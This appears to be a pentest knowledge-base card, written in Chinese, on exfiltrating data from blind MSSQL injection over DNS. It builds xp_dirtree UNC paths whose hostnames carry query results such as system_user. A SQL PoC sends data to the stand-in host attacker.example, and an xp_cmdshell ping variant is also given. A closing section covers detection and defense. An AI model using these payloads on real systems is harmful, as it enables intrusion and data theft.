---
id: web-generic-sqli-mssql-xp-dirtree-dns-oob-exfil
title: MSSQL 盲注 DNS 带外：xp_dirtree 的 UNC 路径把查询结果（如 system_user）拼进主机名，SQL Server 解析 UNC 时经 DNS 带出数据
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-xp-dirtree-unc-dns-oob-exfil
tags:
- sqli
- mssql
- sql-server
- oob
- dns
- exfiltration
- xp-dirtree
- blind
- unc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T07:59:32+08:00'
  notes: 已对照原文与图 22-23 核对 xp_dirtree 检测与 system_user 拼 UNC 主机名外带(演示收到 victim.oob.dnsattacker.com)、sysadmin 前提与其他触发函数；与既有 fn_xe/fn_trace 无堆叠函数通道卡为同 sink 不同触发函数(EXEC 用 xp_dirtree vs 子查询函数)，判 related 并存。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-xp-dirtree-dns-oob-exfil/
draft: false
kb_aliases:
- xp_dirtree DNS 外带
- MSSQL xp_dirtree 带外注入
- xp_dirtree UNC 子域名
- xp_fileexists DNS
- xp_subdirs 带外
- sp_add_jobstep DNS
- SQL Server 盲注 OOB
---

## 一句话结论

MSSQL 注入既无回显、布尔/时间通道又不可用时，若当前账号有 sysadmin 权限，可用 `xp_dirtree` 的 UNC 路径让 SQL Server 主动解析攻击者域名：先 `EXEC master..xp_dirtree '\\test.<攻击者域>\'` 看出站，再把 `system_user` 等查询结果拼进 UNC 路径的主机名（`EXEC('master..xp_dirtree "\\'+@data+'.<攻击者域>\foo$"')`），SQL Server 对主机名做 DNS 解析时查询名就把数据带到攻击者的 DNS 日志里。

## 原理

- `xp_dirtree '<path>'[, <depth>[, <file>]]` 是 SQL Server 的扩展存储过程，会按路径访问目录并枚举；传入 `\\host\share\...` 形式的 UNC 路径时，Windows 先对 `host` 做名称解析（DNS），再走 SMB 访问共享。
- 把子查询结果赋给变量（`SELECT @data = (SELECT system_user)`），再用动态 SQL `EXEC('master..xp_dirtree "\\' + @data + '.attacker.example\foo$"')` 把数据拼成 UNC 的主机名部分；SQL Server 发出的 DNS 查询名就是 `<数据>.attacker.example`，攻击者权威 DNS 日志记录该查询即可还原数据（演示中收到 `victim.attacker.example`）。
- 为什么成立：UNC 路径把「主机名」当作数据载体，DNS 查询由数据库服务端发起，脱离应用响应与回显；SQL Server 服务账户通常允许出站 DNS。
- 权限门槛：执行 `xp_dirtree` 等扩展存储过程需要 sysadmin（原文限制条件：数据库需是 sysadmin 权限）。
- 长度限制：DNS 单个标签 ≤ 63 字节、完整域名 ≤ 253 字节，`@data varchar(1024)` 也有限，长数据用 `SUBSTR`/`HEX` 分段；报错不影响 DNS 已发出。

## 触发条件

- 存在 MSSQL 注入且页面无回显（或布尔/时间盲注被限制），能执行 `EXEC` 调用存储过程。
- 当前数据库账号具备 sysadmin 权限。
- SQL Server 所在主机（原文演示为 Windows）可出站做 DNS 解析到攻击者域名，且 UNC 访问的主机名会被解析。
- 攻击者拥有可看 DNS 查询日志的权威 DNS/自建 DNS 或 dnslog 平台。

## 利用步骤

1. 准备可控 DNS 日志：自建权威 DNS 或 dnslog 子域。
2. 检测：注入 `EXEC master..xp_dirtree '\\test.<攻击者域>\'`，在 DNS 日志看到 `test.<攻击者域>` 查询即确认可出站。
3. 外带：`DECLARE @data varchar(1024); SELECT @data = (SELECT system_user); EXEC('master..xp_dirtree "\\'+@data+'.<攻击者域>\foo$"');`。
4. 在 DNS 日志读取 `<数据>.<攻击者域>` 记录，还原 `system_user`；换子查询（库名、表名、字段值）重复带出，长数据 `SUBSTR`/`HEX` 分段。
5. 同一入口的其他触发函数：`xp_fileexists`、`xp_subdirs`、`xp_getfiledetails`、`sp_add_jobstep`（同样接受路径/主机名触发名称解析）。

## PoC

```sql
-- 1) 检测是否可出站解析
EXEC master..xp_dirtree '\\test.attacker.example\';

-- 2) 用 system_user 作为 UNC 主机名带出
DECLARE @data varchar(1024);
SELECT @data = (SELECT system_user);
EXEC('master..xp_dirtree "\\'+@data+'.attacker.example\foo$"');
-- DNS 日志收到: <system_user>.attacker.example
```

说明：仅用于授权测试；要求 sysadmin 权限。原文演示在 DNS 日志看到 `victim.attacker.example`。

## 变体与关联

- [[web-generic-sqli-dnslog-oob-exfiltration]]（MySQL `LOAD_FILE` UNC、MSSQL `xp_cmdshell ping`、`sp_OACreate`、Oracle `utl_inaddr` 的通用 SQLi DNS 外带）。
- [[web-generic-sqli-mssql-dns-oob-fn-xe-trace-file-unc]]（堆叠查询/EXEC 受限时用 `fn_xe_file_target_read_file`、`fn_trace_gettable` 等函数拼 UNC）。
- [[pentest-ad-mssql-xp-dirtree-ntlm-stealer-responder-hash]]（同一 `xp_dirtree` 的 UNC 触发，但目的是让 Responder 捕获 Net-NTLMv2 哈希而非 DNS 带出数据）。
- [[web-generic-sqli-mssql-xp-dirtree-webroot-enumeration]]（xp_cmdshell 被拦时用 xp_dirtree 递归列目录找 webroot）。
- 变体：`xp_cmdshell` 可用时 `EXEC xp_cmdshell 'ping -n 1 <数据>.attacker.example'`；`sp_OACreate` 走 HTTP；数据过长用 `HEX(SUBSTR(...))` 分段。
- 边界：非 sysadmin、目标禁止出站 DNS、UNC 解析被策略限制时失效。

## 检测与防御

- 检测：SQL 日志/审计中出现 `xp_dirtree`、`xp_fileexists`、`xp_subdirs`、`sp_add_jobstep` 与 `EXEC(` 动态拼接；数据库主机向陌生域名发起 DNS 查询（子域名含用户名/表名/hex 片段）；SMB 出站连接。
- 防御：参数化查询消除注入；数据库账号最小权限、撤销 sysadmin；禁用不必要的扩展存储过程（`xp_dirtree` 等）并把出站 DNS/SMB 限制到受信目标；监控异常 DNS 查询。
